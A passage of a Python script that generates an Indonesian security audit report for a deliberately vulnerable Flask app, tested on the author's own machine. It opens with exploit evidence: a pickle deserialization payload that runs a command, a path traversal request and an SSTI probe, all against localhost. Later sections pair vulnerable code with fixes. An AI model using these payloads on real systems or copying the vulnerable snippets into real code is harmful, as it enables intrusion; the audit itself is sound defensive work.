$ python3 -c 'import base64,pickle,subprocess; print(base64.b64encode(pickle.dumps(
    type("E",(object,),{"__reduce__":lambda s:(subprocess.check_output,(["id"],))})())).decode())'
gASV...
$ curl -s -d "payload=gASV..." http://127.0.0.1:5000/tools/import
Imported: b'uid=1000(hafizhtux) gid=1000(hafizhtux) groups=1000(hafizhtux)...'
""")

h3(doc, "Path Traversal - membaca file aplikasi")
add_code(doc, """
$ curl -s "http://127.0.0.1:5000/download?file=../../requirements.txt"
Flask==3.0.3
requests==2.31.0
PyYAML==6.0.2
gunicorn==22.0.0
""")

h3(doc, "SSTI - evaluasi template")
add_code(doc, """
$ curl -s "http://127.0.0.1:5000/tools/greet?name=%7B%7B7*7%7D%7D"
Halo, 49!
""")

page_break(doc)

# ===========================================================================
# 9. OWASP TOP 10
# ===========================================================================
h1(doc, "9. Pemetaan OWASP Top 10:2021")
mapping = [
    ["A01 Broken Access Control", "IDOR catatan, admin tanpa login, path traversal, open redirect, aksi lewat GET", "Critical"],
    ["A02 Cryptographic Failures", "MD5 tanpa salt, secret key hardcoded 'secret123', cookie tanpa Secure/SameSite", "High"],
    ["A03 Injection", "SQLi login & search, XSS, command injection, SSTI", "Critical"],
    ["A04 Insecure Design", "Tanpa rate limit, tanpa kebijakan password, token reset dapat diprediksi", "High"],
    ["A05 Security Misconfiguration", "debug=True, stack trace bocor, header keamanan tidak ada, kredensial default", "High"],
    ["A06 Vulnerable Components", "Flask 3.0.3 dan requests 2.31.0 memiliki advisory", "Medium"],
    ["A07 Auth Failures", "Enumerasi user, password lemah, MD5, tanpa lockout, token reset MD5", "High"],
    ["A08 Data Integrity Failures", "pickle.loads dan yaml.load pada input pengguna", "Critical"],
    ["A09 Logging & Monitoring", "Tidak ada log login gagal, tidak ada audit trail aksi admin", "Medium"],
    ["A10 SSRF", "/tools/fetch mengambil URL sembarang termasuk alamat internal", "High"],
]
add_table(doc, ["Kategori", "Temuan Terkait", "Severity"], mapping, widths=[4.6, 10.0, 1.8], severity_col=2)

# ===========================================================================
# 10. ANALISIS RISIKO
# ===========================================================================
h1(doc, "10. Analisis Risiko")
para(doc, "Severity tidak hanya ditentukan oleh scanner, tetapi juga dampak bisnis dan kemudahan eksploitasi. "
          "Skala yang dipakai: Critical, High, Medium, Low.")

risk = [
    ["RCE via pickle / command injection", "Sangat tinggi (server diambil alih)", "Tinggi (endpoint terbuka)", "Critical"],
    ["SQL Injection login", "Tinggi (bypass auth, akses data)", "Tinggi (payload sederhana)", "Critical"],
    ["IDOR catatan privat", "Tinggi (kebocoran kredensial)", "Tinggi (ganti angka ID)", "High"],
    ["XSS tersimpan/terpantul", "Tinggi (session hijacking)", "Sedang (butuh korban membuka)", "High"],
    ["Path traversal", "Tinggi (baca/tulis file)", "Tinggi (parameter GET)", "High"],
    ["Debugger aktif", "Tinggi (RCE bila PIN ditebak)", "Sedang", "High"],
    ["MD5 password", "Tinggi (crack cepat)", "Sedang (butuh hash)", "Medium"],
    ["Dependency CVE", "Sedang", "Rendah-menengah", "Medium"],
]
add_table(doc, ["Temuan", "Dampak", "Kemudahan", "Risiko"], risk, widths=[5.4, 5.0, 4.0, 2.0], severity_col=3)

# ===========================================================================
# 11. REKOMENDASI
# ===========================================================================
h1(doc, "11. Rekomendasi Perbaikan")
para(doc, "Rekomendasi dikelompokkan per akar masalah agar perbaikan tidak bersifat tambal sulam.")

h2(doc, "11.1 Query Parametris (SQL Injection)")
add_code(doc, """
# Rentan
query = "SELECT * FROM users WHERE username = '" + username + "' AND password = '" + md5(pw) + "'"
db.execute(query)

# Aman
db.execute("SELECT * FROM users WHERE username = ? AND password = ?", (username, hash_password(pw)))
""")
para(doc, "Gunakan parameterized query di semua tempat (termasuk LIKE) dan ORM bila memungkinkan.", size=9.5)

h2(doc, "11.2 Password Hashing yang Kuat")
add_code(doc, """
# Rentan: hashlib.md5(password)
# Aman: argon2 / bcrypt / scrypt, gunakan library standar
from werkzeug.security import generate_password_hash, check_password_hash
stored = generate_password_hash(password, method="scrypt")
check_password_hash(stored, password)
""")

h2(doc, "11.3 Hilangkan Eksekusi Kode dan Perintah")
add_code(doc, """
# Rentan
subprocess.check_output("ping -c 1 " + host, shell=True)
pickle.loads(base64.b64decode(payload))
yaml.load(document, Loader=yaml.Loader)

# Aman
subprocess.run(["ping", "-c", "1", host], check=True, timeout=5)
json.loads(payload)          # format data tanpa eksekusi
yaml.safe_load(document)
""")

h2(doc, "11.4 Otorisasi dan Anti-IDOR")
add_code(doc, """
# Rentan
note = db.execute("SELECT * FROM notes WHERE id = ?", (note_id,)).fetchone()

# Aman: batasi query berdasarkan pemilik / role
note = db.execute(
    "SELECT * FROM notes WHERE id = ? AND (owner_id = ? OR ? = 1)",
    (note_id, session["user_id"], session.get("is_admin", 0)),
).fetchone()
if not note:
    abort(404)
""")

h2(doc, "11.5 XSS dan Header Keamanan")
bullets(doc, [
    "Hapus filter |safe pada konten pengguna; gunakan auto-escaping Jinja2 atau sanitizer (bleach) bila HTML memang dibutuhkan.",
    "Pasang CSP yang ketat, X-Content-Type-Options: nosniff, X-Frame-Options/frame-ancestors, Referrer-Policy, dan Permissions-Policy.",
    "Set cookie: HttpOnly, Secure, SameSite=Lax/Strict.",
])

h2(doc, "11.6 Desain Autentikasi")
bullets(doc, [
    "Rate limiting dan account lockout (mis. Flask-Limiter / fail2ban aplikasi).",
    "Pesan error generik ('username atau password salah') untuk mencegah enumerasi.",
    "Token reset: acak 256-bit, sekali pakai, kedaluwarsa <= 30 menit, disimpan sebagai hash.",
    "Validasi kekuatan password dan wajibkan MFA untuk admin.",
])

h2(doc, "11.7 Konfigurasi Runtime")
bullets(doc, [
    "Matikan debug (app.debug = False), jangan pernah ekspos Werkzeug debugger di jaringan.",
    "Bind ke 127.0.0.1 di belakang reverse proxy (nginx / Cloud Run) yang menangani TLS.",
    "Pindahkan secret ke environment variable / Secret Manager, rotasi 'secret123' segera.",
    "Batasi ukuran dan tipe file upload, simpan di luar web root, dan acak nama file (secure_filename + UUID).",
])

h2(doc, "11.8 Dependensi dan Monitoring")
bullets(doc, [
    "Upgrade Flask >= 3.1.3 dan requests >= 2.33.0 (atau versi perbaikan terbaru).",
    "Aktifkan Dependabot/Renovate dan pip-audit di CI.",
    "Tambahkan audit log (login sukses/gagal, akses admin, perubahan data) dan kirim ke SIEM.",
    "Pasang WAF (Cloud Armor) dan alert untuk pola serangan umum.",
])

# ===========================================================================
# 12. RENCANA PERBAIKAN
# ===========================================================================
h1(doc, "12. Rencana Perbaikan Bertahap")
plan = [
    ["P0", "Matikan debug, hapus endpoint berbahaya (pickle, yaml, shell), perbaiki SQLi login", "1-2 hari", "Menutup jalur RCE & bypass auth"],
    ["P0", "Perbaiki otorisasi (IDOR, admin), path traversal, validasi upload", "2-3 hari", "Menutup akses data tidak sah"],
    ["P1", "Ganti MD5 dengan scrypt/Argon2, token reset acak, CSRF protection", "1-2 hari", "Memperkuat autentikasi"],
    ["P1", "Escape output / hapus |safe, tambahkan security headers dan cookie flags", "1 hari", "Menutup XSS & mitigasi"],
    ["P1", "Upgrade dependensi + lockfile", "0,5 hari", "Menutup CVE komponen"],
    ["P2", "Rate limiting, validasi input, logging terpusat, test keamanan regresi", "3-5 hari", "Pengerasan berkelanjutan"],
    ["P2", "Pipeline CI/CD keamanan (Tahap 2) dan WAF/IAM/KMS di GCP (Tahap 3)", "5-7 hari", "Otomasi & pertahanan berlapis"],
]
add_table(doc, ["Prioritas", "Pekerjaan", "Estimasi", "Alasan"], plan, widths=[1.8, 7.0, 2.2, 5.4])

# ===========================================================================
# 13. KESIMPULAN
# ===========================================================================
h1(doc, "13. Kesimpulan")
para(doc, "CatatanKu gagal pada hampir seluruh kategori OWASP Top 10:2021. Kombinasi SQL Injection, eksekusi kode "
          "melalui deserialization, command injection, dan otorisasi yang tidak ada membuat aplikasi ini dapat diambil "
          "alih sepenuhnya oleh penyerang jarak jauh. SonarQube memberi Security Rating E, OWASP ZAP menemukan 4 jenis "
          "alert High, dan pengujian manual mengonfirmasi 10 celah yang dapat dieksploitasi.")
para(doc, "Kabar baiknya, akar masalahnya terbatas dan berulang: input pengguna dipercaya mentah-mentah, otorisasi "
          "tidak diperiksa, dan konfigurasi produksi tidak dipisahkan dari mode pengembangan. Dengan mengerjakan "
          "prioritas P0-P1 pada Bab 12, risiko tertinggi dapat diturunkan secara signifikan dalam waktu sekitar satu minggu.")
para(doc, "Tahap berikutnya: (Tahap 2) membangun pipeline GitHub Actions yang menjalankan SAST, DAST, SCA, dan secret "
          "scanning secara otomatis; (Tahap 3) menerapkan pertahanan cloud di GCP berupa WAF Cloud Armor, IAM least "
          "privilege, dan enkripsi CMEK.")

# ===========================================================================
# LAMPIRAN
# ===========================================================================
h1(doc, "Lampiran A - Artefak dan Perintah Reproduksi")
para(doc, "Seluruh hasil scan disimpan di repositori pada folder docs/audit/ dan dapat dihasilkan ulang dengan perintah berikut.")
add_table(
    doc,
    ["Artefak", "Lokasi", "Cara Menghasilkan"],
    [
        ["ZAP baseline", "docs/audit/zap_baseline_scan.json", "podman run ... zap-baseline.py -t http://127.0.0.1:5000"],
        ["ZAP full scan", "docs/audit/zap_full_scan.json", "podman run ... zap-full-scan.py -t http://127.0.0.1:5000 -m 10"],
        ["SonarQube issues", "docs/audit/sonarqube_issues.json", "curl -u TOKEN: \"$SONAR/api/issues/search?componentKeys=catatanku\""],
        ["SonarQube measures", "docs/audit/sonarqube_measures.json", "curl -u TOKEN: \"$SONAR/api/measures/component?component=catatanku...\""],
        ["Bandit", "docs/audit/bandit.json", "bandit -r app.py seed.py -f json -o docs/audit/bandit.json"],
        ["pip-audit", "docs/audit/pip_audit.json", "pip-audit -r requirements.txt --format json"],
        ["Bukti eksploitasi", "docs/audit/evidence/", "scripts/collect_evidence.sh"],
    ],
    widths=[3.2, 5.6, 7.6],
    font_size=8.5,
)

para(doc, "")
para(doc, "Catatan etika: aplikasi target sengaja rentan dan seluruh pengujian dilakukan pada lingkungan milik sendiri dengan data dummy. "
          "Tidak ada sistem pihak ketiga yang diuji.", italic=True, size=9, color=BLACK)

doc.save(OUT)
print("Laporan tersimpan:", OUT)
